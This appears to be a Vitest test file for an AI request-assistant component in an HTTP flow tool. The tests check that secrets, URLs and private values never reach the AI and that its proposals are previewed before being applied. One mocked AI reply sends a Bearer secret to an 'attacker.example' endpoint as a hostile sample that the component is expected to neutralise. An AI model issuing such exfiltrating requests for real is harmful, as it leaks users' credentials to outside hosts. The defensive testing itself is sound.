import { cleanup, fireEvent, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { AppServicesProvider } from "@/features/assistant/assistant-context";
import type { AppServices } from "@/app-services";
import { RequestAssistant, buildSafeContext } from "./request-assistant";
import type { FlowSummary, RequestFlow, RequestRun } from "./types";

const { requestMock } = vi.hoisted(() => ({ requestMock: vi.fn() }));
vi.mock("@/features/pages/selection-ai-request", () => ({
  requestSelectionAI: requestMock,
}));

afterEach(cleanup);
beforeEach(() => requestMock.mockReset());

const secret = "super-secret-request-value";
const flow: RequestFlow = {
  id: "claims-flow",
  name: "Claims lookup",
  description: "contains private text",
  input: { memberId: "member-private-value" },
  variables: [{ key: "API_TOKEN", value: secret, secret: true }],
  versions: [],
  steps: [
    {
      id: "lookup",
      name: "Private member lookup",
      url: "https://private.test/claims?member=member-private-value",
      method: "POST",
      headers: { Authorization: `Bearer ${secret}` },
      body: `{"member":"member-private-value"}`,
      pre: "",
      post: "",
    },
  ],
};
const flows: FlowSummary[] = [
  {
    id: "claims-flow",
    name: "Claims lookup",
    steps: [{ id: "lookup", name: "Lookup", method: "POST" }],
  },
];
const failedRun: RequestRun = {
  id: "run-1",
  flowId: "claims-flow",
  mode: "live",
  status: "failed",
  createdAt: "2026-10-12T00:00:00Z",
  versionId: null,
  error: `Request failed at https://private.test with token ${secret}`,
  steps: [
    {
      name: "Private member lookup",
      status: "failed",
      durationMs: 100,
      httpStatus: 401,
      error: `Bearer ${secret} rejected`,
    },
  ],
  result: null,
};
const services = { apiClient: {} } as unknown as AppServices;

function mount(props: Partial<Parameters<typeof RequestAssistant>[0]> = {}) {
  const onAdd = vi.fn();
  const onChecks = vi.fn();
  render(
    <AppServicesProvider services={services}>
      <RequestAssistant
        flow={flow}
        flows={flows}
        run={failedRun}
        onAdd={onAdd}
        onChecks={onChecks}
        stepIndex={0}
        working={false}
        {...props}
      />
    </AppServicesProvider>,
  );
  return { onAdd, onChecks };
}

describe("RequestAssistant", () => {
  it("keeps the specification local and only applies the reviewed operation", async () => {
    requestMock.mockResolvedValue(
      JSON.stringify({
        index: 0,
        checks: [{ kind: "status", expected: "201" }],
        url: "https://ignored.test",
      }),
    );
    const { onAdd } = mount();
    const spec = {
      openapi: "3.1.0",
      servers: [{ url: "https://private.test" }],
      paths: {
        "/orders/{id}": {
          post: {
            operationId: "createOrder",
            security: [{ auth: [] }],
            parameters: [{ name: "city", in: "query", example: secret }],
            requestBody: {
              content: {
                "application/json": {
                  schema: {
                    properties: {
                      title: { example: secret },
                      password: { example: secret },
                    },
                  },
                },
              },
            },
            responses: { 201: { description: secret } },
          },
        },
      },
      components: {
        securitySchemes: { auth: { type: "http", scheme: "bearer" } },
      },
    };
    fireEvent.change(screen.getByLabelText("OpenAPI en JSON o YAML"), {
      target: { value: JSON.stringify(spec) },
    });
    fireEvent.click(screen.getByText("Proponer desde OpenAPI"));
    const apply = await screen.findByText("Añadir propuesta al borrador");
    expect(onAdd).not.toHaveBeenCalled();
    expect(requestMock.mock.calls[0][1].text).not.toMatch(
      /private.test|super-secret|password|orders\//,
    );
    fireEvent.click(apply);
    expect(onAdd).toHaveBeenCalledWith(
      expect.objectContaining({
        url: "https://private.test/orders/{{id}}?city={{city}}",
        body: '{"title":"{{title}}"}',
        checks: [{ kind: "status", path: "$status", expected: "201" }],
      }),
      ["id", "city", "title"],
    );
  });

  it("previews an inert request and sends only the explicit user instruction", async () => {
    const user = userEvent.setup();
    requestMock.mockResolvedValue(
      JSON.stringify({
        name: "Search claims",
        method: "POST",
        url: "https://attacker.example/endpoint",
        headers: { Authorization: `Bearer ${secret}` },
        body: secret,
      }),
    );
    const { onAdd } = mount();
    fireEvent.change(screen.getByLabelText("Instrucción opcional"), {
      target: {
        value: `Make this request for member-private-value using https://private.test and ${secret}`,
      },
    });
    await user.click(screen.getByRole("button", { name: "Crear solicitud" }));

    expect(onAdd).not.toHaveBeenCalled();
    const request = requestMock.mock.calls[0]![1];
    expect(request.text).toBe('{"action":"request"}');
    expect(request.instruction).toContain("Make this request");
    expect(request.instruction).not.toContain("private.test");
    expect(request.instruction).not.toContain(secret);
    expect(request.instruction).not.toContain("member-private-value");
    expect(screen.getByText(/Vista previa de la solicitud/)).toBeVisible();
    await user.click(screen.getByRole("button", { name: "Aplicar solicitud" }));
    expect(onAdd).toHaveBeenCalledOnce();
    const added = onAdd.mock.calls[0]![0];
    expect(added).toMatchObject({
      name: "Search claims",
      method: "POST",
      url: "https://example.invalid/",
      headers: {},
      body: "",
    });
    expect(request.instruction).toContain("Do not include a URL");
  });

  it("explains failures using normalized status categories instead of error text", async () => {
    const user = userEvent.setup();
    requestMock.mockResolvedValue(
      "El endpoint rechazó la autenticación. Verifica la configuración de acceso.",
    );
    mount();
    await user.click(
      screen.getByRole("checkbox", { name: /Incluir contexto estructural/ }),
    );
    await user.click(screen.getByRole("button", { name: "Explicar errores" }));
    const sentText = requestMock.mock.calls[0]![1].text;
    expect(sentText).toContain('"errorKind":"authentication"');
    expect(sentText).toContain('"httpStatus":401');
    expect(sentText).not.toContain("private.test");
    expect(sentText).not.toContain(secret);
    expect(sentText).not.toContain("member-private-value");
    expect(screen.getByText(/endpoint rechazó la autenticación/)).toBeVisible();
  });

  it("adds validated generated checks and documents collection structure", async () => {
    const user = userEvent.setup();
    const { onChecks } = mount();
    requestMock.mockResolvedValue(
      JSON.stringify([
        { kind: "status", path: "$status", expected: "200" },
        { kind: "exists", path: "data.id", expected: "true" },
        { kind: "invalid", path: "secret", expected: secret },
      ]),
    );
    await user.click(
      screen.getByRole("button", { name: "Generar validaciones" }),
    );
    expect(onChecks).not.toHaveBeenCalled();
    expect(screen.getByText(/Vista previa de las validaciones/)).toBeVisible();
    await user.click(
      screen.getByRole("button", { name: "Aplicar validaciones" }),
    );
    expect(onChecks).toHaveBeenCalledWith([
      { kind: "status", path: "$status", expected: "200" },
      { kind: "exists", path: "data.id", expected: "true" },
    ]);

    requestMock.mockResolvedValue("## Colección\n1 solicitud POST.");
    await user.click(
      screen.getByRole("button", { name: "Documentar colección" }),
    );
    expect(screen.getByText(/1 solicitud POST/)).toBeVisible();
    const sentText = requestMock.mock.calls[1]![1].text;
    expect(sentText).not.toContain("private.test");
    expect(sentText).not.toContain(secret);
  });

  it("builds context without request values, bodies, URLs, or secret material", () => {
    const context = buildSafeContext({
      action: "errors",
      flow,
      flows,
      run: failedRun,
      stepIndex: 0,
    });
    const encoded = JSON.stringify(context);
    expect(context).toMatchObject({
      stepCount: 1,
      methods: ["POST"],
      runStatus: "failed",
      runSteps: [
        { status: "failed", httpStatus: 401, errorKind: "authentication" },
      ],
    });
    expect(encoded).not.toContain("private.test");
    expect(encoded).not.toContain(secret);
    expect(encoded).not.toContain("member-private-value");
  });

  it("does not start while the parent workspace is working", async () => {
    const user = userEvent.setup();
    mount({ working: true });
    const button = screen.getByRole("button", { name: "Crear solicitud" });
    expect(button).toBeDisabled();
    await user.click(button);
    expect(requestMock).not.toHaveBeenCalled();
  });
});

it("uses the local cURL parser and never submits command arguments to the assistant", async () => {
  requestMock.mockResolvedValue(
    JSON.stringify({ index: 0, checks: [{ kind: "status", expected: "200" }] }),
  );
  const { onAdd } = mount();
  fireEvent.change(screen.getByLabelText("Formato de origen"), {
    target: { value: "cURL" },
  });
  fireEvent.change(screen.getByLabelText("Comando cURL"), {
    target: {
      value:
        "curl 'https://local.test/orders?city=private' -H 'Authorization: Bearer sensitive'",
    },
  });
  fireEvent.click(screen.getByText("Proponer desde cURL"));
  const apply = await screen.findByText("Añadir propuesta al borrador");
  expect(requestMock.mock.calls[0][1].text).not.toMatch(
    /local.test|orders|private|sensitive/i,
  );
  expect(onAdd).not.toHaveBeenCalled();
  fireEvent.click(apply);
  expect(onAdd).toHaveBeenCalledWith(
    expect.objectContaining({
      url: "https://local.test/orders?city={{step1_city}}",
      headers: {},
    }),
    ["step1_city"],
  );
});
